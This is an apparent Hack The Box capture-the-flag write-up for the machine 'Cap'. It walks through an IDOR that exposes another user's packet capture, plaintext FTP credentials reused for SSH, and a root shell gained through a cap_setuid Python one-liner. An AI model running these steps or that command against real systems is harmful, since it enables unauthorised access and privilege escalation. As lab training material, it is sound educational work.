# HTB: Cap — Writeup

**Platform:** Hack The Box
**Machine:** Cap
**Difficulty:** Easy
**OS:** Linux (Ubuntu 20.04)

---

## 1. Reconnaissance

Started with an Nmap scan to enumerate open ports and running services:

```bash
nmap -sV -sC 10.129.238.255
```

**Results:**

| Port | Service | Version |
|------|---------|---------|
| 21/tcp | ftp | vsftpd 3.0.3 |
| 22/tcp | ssh | OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 |
| 80/tcp | http | Gunicorn (Security Dashboard) |

The web server on port 80 was running a "Security Dashboard" application behind Gunicorn, which immediately stood out as the most promising attack surface.

---

## 2. Web Enumeration — IDOR Vulnerability

Browsing to the dashboard, the page initially loaded at:

```
http://10.129.238.255/data/1
```

This showed the dashboard for a user labeled "Nathan" — a network traffic summary with packet counts and a navigation sidebar.

The URL pattern `/data/<id>` was a strong hint of an **Insecure Direct Object Reference (IDOR)**. By simply decrementing the ID in the URL:

```
http://10.129.238.255/data/0
```

I landed on a different data set — a network traffic summary (packet counts, IP/TCP/UDP packet stats) with a **Download** button, letting me grab a `.pcap` file of captured traffic that didn't belong to my own session. This confirmed the app does not check whether the logged-in user actually owns the requested resource ID — a classic IDOR.

---

## 3. Extracting Credentials from the PCAP

Downloading the `.pcap` file from the IDOR'd endpoint and opening it in Wireshark revealed a captured **FTP session** in plaintext, including the full login:

```
Request: USER nathan
Request: PASS [REDACTED]
```

Since FTP transmits credentials unencrypted, the full username and password were sitting right there in the packet capture.

---

## 4. Foothold — SSH as `nathan`

With the leaked credentials, I tried logging in over SSH (since port 22 was also open) rather than FTP, and it worked:

```bash
ssh nathan@10.129.238.255
```

Login was successful, giving shell access as the user `nathan`. From here, the user flag was retrieved:

```bash
nathan@cap:~$ cat user.txt
[REDACTED]
```

---

## 5. Privilege Escalation — Linux Capabilities

Rather than hunting for SUID binaries, I checked for **Linux capabilities** set on binaries across the filesystem:

```bash
getcap -r / 2>/dev/null
```

**Output:**

```
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
/usr/bin/ping = cap_net_raw+ep
/usr/bin/traceroute6.iputils = cap_net_raw+ep
/usr/bin/mtr-packet = cap_net_raw+ep
/usr/lib/.../gst-ptp-helper = cap_net_bind_service,cap_net_admin+ep
```

The key finding here was:

```
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
```

The `cap_setuid` capability on the Python binary means it can call `setuid()` and change its effective user ID — including to `0` (root) — without needing a full SUID bit on the file. This is a well-known privilege escalation vector (documented on GTFOBins under Python's "Capabilities" section).

I exploited it directly:

```bash
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/sh")'
```

This dropped me into a root shell:

```bash
# whoami
root
```

From there, I grabbed the root flag:

```bash
# cd root
# ls
root.txt  snap
# cat root.txt
[REDACTED]
```

---

## 6. Summary / Attack Chain

1. **Recon:** Nmap revealed FTP, SSH, and a web dashboard.
2. **Web app (IDOR):** Incrementing the `/data/<id>` parameter exposed another user's downloadable PCAP file.
3. **Credential leak:** The PCAP contained a plaintext FTP login (`nathan` / password) captured in the traffic.
4. **Foothold:** Reused the leaked credentials over SSH to get a shell as `nathan`.
5. **PrivEsc:** `getcap` revealed `cap_setuid` on `/usr/bin/python3.8`, allowing a `setuid(0)` call to spawn a root shell.
6. **Root.**

---

## 7. Key Takeaways

- **IDOR bugs** are easy to miss but trivial to exploit — always test object IDs in URLs for access control issues, not just SQL injection or XSS.
- **Never trust FTP for sensitive data** — it transmits everything, including credentials, in plaintext. Anyone capturing traffic (or finding a stray PCAP) can read it directly.
- **Linux capabilities are just as dangerous as SUID bits** if misconfigured. `getcap -r /` should always be part of a privilege escalation checklist, not just `find / -perm -4000`.
- Credential reuse across services (FTP → SSH) is common in real environments and a reliable escalation path once one service is compromised.

---

*Writeup by Anton — solved as practice on Hack The Box.*
